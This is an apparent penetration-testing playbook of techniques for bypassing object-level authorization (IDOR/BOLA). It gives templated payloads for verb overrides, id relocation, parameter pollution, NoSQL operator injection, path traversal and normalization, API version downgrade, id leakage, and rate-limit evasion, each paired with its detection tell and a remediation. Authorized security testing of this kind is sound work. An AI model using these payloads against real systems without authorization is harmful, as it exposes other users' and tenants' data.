# IDOR/BOLA Bypass Playbook — `godmode-idor`

When an object endpoint returns `403`/`404`/empty, the access check may still be bypassable — or absent and merely hidden by request shape. Each technique is paired with the control it defeats and the tell it leaves. Vary **one dimension at a time** so you learn which inconsistency the bug is (that detail is the remediation). Authorized scope only.

---

## 1. Verb / method

| Defeats | Technique | Tell |
|---|---|---|
| route guards only `GET` | `POST`/`PUT`/`PATCH`/`DELETE`/`HEAD`/`OPTIONS` on the same object | unusual verb on a sensitive route in logs |
| framework method routing | `HEAD` returns headers of a guarded `GET`; `OPTIONS` leaks allowed verbs | `HEAD`/`OPTIONS` bursts |
| gateway method map | `X-HTTP-Method-Override: GET`, `X-Method-Override: GET`, `X-HTTP-Method: GET` | override header present |

## 2. Identifier location

The authz layer often reads the id from one place and the data layer from another.

```text
path  /orders/{A}   ->  move id to   ?id={B}     (query)
query ?id={A}       ->  body {"id":{B}}           (JSON)
body  {"id":{A}}    ->  header X-User-Id: {B}
header/cookie trusted for scope -> change cookie uid / X-Tenant to the neighbour
```

## 3. Parameter pollution (HPP)

```text
?id={A}&id={B}         ?id={B}&id={A}            # try both orders
{"id":{A},"id":{B}}    (duplicate JSON key — parser keeps first or last)
/orders/{A}?id={B}     /orders/{A};id={B}        # path vs matrix/query
```
Defeats: authz reads the first occurrence, the ORM/handler the last (or vice-versa). Tell: duplicate keys/params in one request. See `godmode-parameter-pollution`.

## 4. Type / shape juggling

```text
{"id":{B}}        baseline
{"id":"{B}"}      string vs int — breaks numeric-equality ownership checks
{"id":{B}.0}      float
{"id":[{B}]}      array — check inspects scalar, lookup takes element 0
{"id":{"$ne":{A}}}  object — reaches NoSQL operator (godmode-sqli)
{"id":{"id":{B}}}   nested — binds past a shallow check
```

## 5. Path normalization / confusion (proxy vs app disagree)

```text
/api/orders/{B}/        trailing slash          /api/orders/{B}.json   suffix route
/api/orders/{B}%2f      encoded slash           /api/orders/%2e/{B}    dot segment
/api/orders/{A}/../{B}  traversal to sibling    /api/Orders/{B}        case
/api/orders/{B}..;/     matrix-param smuggle     //api//orders//{B}    double slash
```
Defeats: WAF/proxy ACL matches the literal path; the app routes the normalized one. Tell: encoded/odd path bytes that normalize to a protected route. (Cross-ref the proxy CVEs in `godmode-access-control`.)

## 6. API version / surface downgrade

```text
/v2/orders/{B}   ->   /v1/orders/{B}   /v0/   /beta/   /internal/   /legacy/
REST route locked   ->   same object via GraphQL node()/query
web host guarded    ->   mobile/partner API host with the same backend, weaker checks
```
Old versions and alternate surfaces frequently predate the authorization fix.

## 7. Content-type flip

```text
application/json  <->  application/x-www-form-urlencoded  <->  application/xml  <->  multipart
```
Defeats: authz middleware parses only one body format; the other reaches the handler unchecked.

## 8. Leak-first (quieter than brute force, and proves reachability)

Before enumerating, make a legitimate feature hand you a valid target id:

```text
list/search endpoints      ?q=   /api/orders?limit=100   (other tenants' ids leak)
exports / reports          CSV/PDF/job output embeds foreign ids
GraphQL introspection      node()/connection queries enumerate ids
error messages / 302       Location:, stack traces, validation echoes
public profiles / referer  avatar URLs, share links, Referer on outbound links
old caches / wayback       archived responses with live ids
```

## 9. Rate-limit / anomaly evasion (keep it minimal & authorized)

```text
- confirm enumerability with 2-3 ids, then STOP — state theoretical scope in the report
- GraphQL aliasing/batching packs many reads into one request (but is loud; cap N)
- throttle (a few req/s), randomize order, prefer leaked ids over sequential walking
```
Sequential id walking is the single loudest IDOR tell — anomaly detection flags one account touching many distinct objects. Prove, don't harvest.

---

## Detection note (for the report)
Tie the working bypass to what the client's stack did/didn't catch: the enforcing layer (WAF/gateway/middleware) and the routing/lookup layer disagreed about the method, id location, shape, path, version, or content-type. Name that exact disagreement — it is both the proof and the fix (canonicalize + authorize at the data layer with `WHERE id=:id AND owner_id=:current_user`).
